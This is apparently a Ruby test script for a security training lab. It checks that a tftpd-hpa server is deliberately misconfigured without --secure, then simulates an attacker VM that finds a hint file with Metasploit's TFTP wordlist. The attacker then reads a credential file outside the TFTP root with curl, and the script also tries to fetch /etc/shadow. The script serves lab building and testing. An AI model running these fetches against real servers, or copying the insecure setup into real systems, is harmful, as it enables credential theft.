require 'shellwords'
require_relative '../../../../../lib/post_provision_test'

class TftpNoChrootFileReadTest < PostProvisionTest
  def initialize
    self.module_name = 'tftp_no_chroot_file_read'
    self.module_path = get_module_path(__FILE__)
    super
  end

  # Inputs: app_directory (where the credential file lives, and an entry the
  # service must serve), username, password and strings_to_leak (all must be in
  # the credential file), directory (where the hint file goes; must equal the
  # tftpd_hpa service's own directory) and hint_filename (the hint's name, which
  # must be in the stock TFTP wordlist).
  # The server settings this module sets (address, secure, extra_directories)
  # are shared with the tftpd_hpa service, so the final values are read from the
  # service's json_inputs, not from this module's.
  # Without --secure tftpd_hpa remaps relative names into its directory, so the
  # hint is fetched by bare name (as a student finds it) and by absolute path.
  # Fetches use curl's tftp:// support, so the target needs no tftp client package.
  def test_module
    super
    app_dir   = self.json_inputs['app_directory']&.first
    username  = self.json_inputs['username']&.first
    password  = self.json_inputs['password']&.first
    leaks     = (self.json_inputs['strings_to_leak'] || []).reject(&:empty?)
    directory = self.json_inputs['directory']&.first
    hint_name = self.json_inputs['hint_filename']&.first
    skip!('app_directory, directory or hint_filename input missing') unless app_dir && directory && hint_name

    conf_file = "#{app_dir}/etc/backup.conf"
    hint_file = "#{directory}/#{hint_name}"

    svc        = get_json_inputs('tftpd_hpa')
    svc_dir    = svc['directory']&.first
    addresses  = (svc['address'] || []).reject(&:empty?)
    address    = addresses.find { |a| a =~ /\A(0\.0\.0\.0)?:/ } || addresses.first
    secure_off = (svc['secure'] || []).any? { |v| v.to_s.downcase == 'false' }
    extra_dirs = (svc['extra_directories'] || []).reject(&:empty?)
    host, port = address.to_s.split(':', 2)
    port       = (port || '69').to_i
    exposed    = host.to_s.empty? || host == '0.0.0.0'
    local_host = exposed ? '127.0.0.1' : host
    # An absolute path in a tftp:// URL needs a double slash (curl drops the first).
    fetch = ->(path) { "curl -sS --max-time 15 tftp://#{local_host}:#{port}//#{path.sub(%r{\A/}, '')}" }

    tier(1) do
      # The hint and the credential file, with modes tftpd-hpa (user tftp) can read
      test_local_command('hint file mode', "stat -c %a #{Shellwords.escape(hint_file)}", '644')
      test_local_command('hint file names the credential file path', "cat #{Shellwords.escape(hint_file)}", conf_file)
      test_local_command('credential file mode', "stat -c %a #{Shellwords.escape(conf_file)}", '644')
      test_local_command('application directory searchable by others', "stat -c %a #{Shellwords.escape(app_dir)}", '755')
      test_local_command('credential file holds the username', "cat #{Shellwords.escape(conf_file)}", "username = #{username}") if username
      test_local_command('credential file holds the password', "cat #{Shellwords.escape(conf_file)}", "password = #{password}") if password
      leaks.each_with_index do |s, i|
        test_local_command("credential file holds strings_to_leak[#{i}]", "cat #{Shellwords.escape(conf_file)}", s)
      end

      # The service must have received what this module set
      if directory == svc_dir
        pass_check('directory matches the tftpd_hpa service directory', directory)
      else
        fail_check('directory matches the tftpd_hpa service directory', "module: #{directory.inspect}, service: #{svc_dir.inspect}")
      end
      if secure_off
        pass_check('service secure input includes false')
      else
        fail_check('service secure input includes false', "secure=#{svc['secure'].inspect}")
      end
      if extra_dirs.include?(app_dir)
        pass_check('service extra_directories includes app_directory', extra_dirs.join(','))
      else
        fail_check('service extra_directories includes app_directory', "extra_directories=#{extra_dirs.inspect}, app_directory=#{app_dir}")
      end
      test_local_command('defaults file has no --secure',
                         'grep -E "^TFTP_OPTIONS=" /etc/default/tftpd-hpa | grep -c -- "--secure"; true', '0')
      test_local_command('defaults file serves the application directory',
                         'grep -E "^TFTP_DIRECTORY=" /etc/default/tftpd-hpa', app_dir)
    end

    tier(2) do
      test_local_command('tftpd-hpa active', 'systemctl is-active tftpd-hpa', 'active')
      if exposed
        pass_check('service listens on every interface', address)
      else
        fail_check('service listens on every interface', "address resolved to #{address.inspect}; this module appends 0.0.0.0:69")
      end
      test_local_command('tftpd listening', "ss -lun | grep -E '(0\\.0\\.0\\.0|\\*):#{port}\\s'", ":#{port}")

      # The hint by bare name (tftpd_hpa's remap rule puts it under the
      # directory) and by absolute path
      test_local_command('hint file served by bare name',
                         "curl -sS --max-time 15 tftp://#{local_host}:#{port}/#{hint_name}", conf_file, tier: 2)
      test_local_command('hint file served by absolute path', fetch.call(hint_file), conf_file, tier: 2)
      # The credential file is outside the TFTP directory, served by absolute path
      test_local_command('credential file served by absolute path', fetch.call(conf_file), "username = #{username}", tier: 2) if username
      test_local_command('password served by absolute path', fetch.call(conf_file), "password = #{password}", tier: 2) if password
      leaks.each_with_index do |s, i|
        test_local_command("strings_to_leak[#{i}] served by absolute path", fetch.call(conf_file), s, tier: 2)
      end

      # tftpd-hpa serves only o+r files, so /etc/shadow stays out of reach (intended)
      out = run_command("#{fetch.call('/etc/shadow')} 2>&1; echo \"rc=$?\"")[:stdout].to_s
      if out =~ /rc=0\s*\z/ && out.include?('root:')
        fail_check('/etc/shadow is not served', out[0, 200], tier: 2)
      else
        pass_check('/etc/shadow is not served', out[0, 200].strip, tier: 2)
      end
    end

    tier(3) do
      # <privilege>=info_leak: there is no shell or uid to assert here; the proof
      # is that a separate attacker VM, reaching the target only over UDP 69,
      # reads the hint and then exfiltrates a credential file that lives OUTSIDE
      # the TFTP root. With no attacker (type='attack') sibling this SKIPs cleanly
      # and tiers 1-2 still run.
      resolved = resolve_attacker('tftp file read from attacker', nil, nil, 3)
      if resolved
        attacker, _attacker_ip, rhost = resolved
        # curl's tftp:// support (Kali/Debian build it in, as the target does for
        # tier 2). Without --secure tftpd-hpa accepts only absolute paths, and an
        # absolute path in a tftp:// URL needs a double slash (curl drops the first).
        afetch = ->(path) { "curl -sS --max-time 20 tftp://#{rhost}:#{port}//#{path.sub(%r{\A/}, '')}" }

        # 0. TFTP cannot list files: the hint's name must be one the student's
        #    scanner tries by default (they add the TFTP directory, since the
        #    server wants absolute paths).
        stock_name = 'hint_filename is in the stock tftpbrute wordlist'
        stock = run_on_system(attacker,
                              "f=/usr/share/metasploit-framework/data/wordlists/tftp.txt; " \
                              "[ -f \"$f\" ] || f=$(find / -xdev -path '*/data/wordlists/tftp.txt' 2>/dev/null | head -1); " \
                              "[ -n \"$f\" ] || { echo NO_LIST; exit 0; }; " \
                              "grep -qxF -- #{Shellwords.escape(hint_name.to_s)} \"$f\" && echo IN_LIST \"$f\" || echo NOT_IN_LIST \"$f\"")
        stock_out = stock[:stdout].to_s
        if stock_out.include?('NOT_IN_LIST')
          fail_check(stock_name, "#{hint_name} is not in #{stock_out.split.last}, so the scanner's defaults will not find it", tier: 3)
        elsif stock_out.include?('IN_LIST')
          pass_check(stock_name, "#{hint_name} is in #{stock_out.split.last} on #{attacker}", tier: 3)
        else
          fail_check(stock_name, "could not find the stock wordlist on #{attacker} (#{stock_out.strip[0, 200].inspect})", tier: 3)
        end

        # 1. Fetch the hint by the bare name the wordlist gives and recover the
        #    absolute path it advertises (the student's first step: learn where
        #    the config lives).
        hint_out = run_on_system(attacker, "curl -sS --max-time 20 tftp://#{rhost}:#{port}/#{hint_name}", timeout: 60)[:stdout].to_s
        add_evidence('hint_from_attacker', "echo #{Shellwords.escape(hint_out)}")
        leaked_path = hint_out[%r{/\S+\.conf}]
        if hint_out.include?(conf_file)
          pass_check('attacker reads the hint over TFTP', "hint at #{hint_file} names #{conf_file}", tier: 3)
        else
          fail_check('attacker reads the hint over TFTP', "hint fetch returned #{hint_out[0, 200].inspect}", tier: 3)
        end

        # 2. Follow the absolute path the hint gave (not a hardcoded one) and fetch
        #    the credential file from outside the TFTP root.
        target_path = leaked_path || conf_file
        conf_out = run_on_system(attacker, afetch.call(target_path), timeout: 60)[:stdout].to_s
        add_evidence('cred_from_attacker', "echo #{Shellwords.escape(conf_out)}")

        if username
          if conf_out.include?("username = #{username}")
            pass_check('attacker exfiltrates the username over TFTP', "from #{target_path}", tier: 3)
          else
            fail_check('attacker exfiltrates the username over TFTP', "fetch of #{target_path} returned #{conf_out[0, 200].inspect}", tier: 3)
          end
        end
        if password
          if conf_out.include?("password = #{password}")
            pass_check('attacker exfiltrates the password over TFTP', "from #{target_path}", tier: 3)
          else
            fail_check('attacker exfiltrates the password over TFTP', "fetch of #{target_path} returned #{conf_out[0, 200].inspect}", tier: 3)
          end
        end
        leaks.each_with_index do |s, i|
          if conf_out.include?(s)
            pass_check("attacker exfiltrates strings_to_leak[#{i}] over TFTP", "from #{target_path}", tier: 3)
          else
            fail_check("attacker exfiltrates strings_to_leak[#{i}] over TFTP", "fetch of #{target_path} returned #{conf_out[0, 200].inspect}", tier: 3)
          end
        end
      end
    end
  end
end

TftpNoChrootFileReadTest.new.run
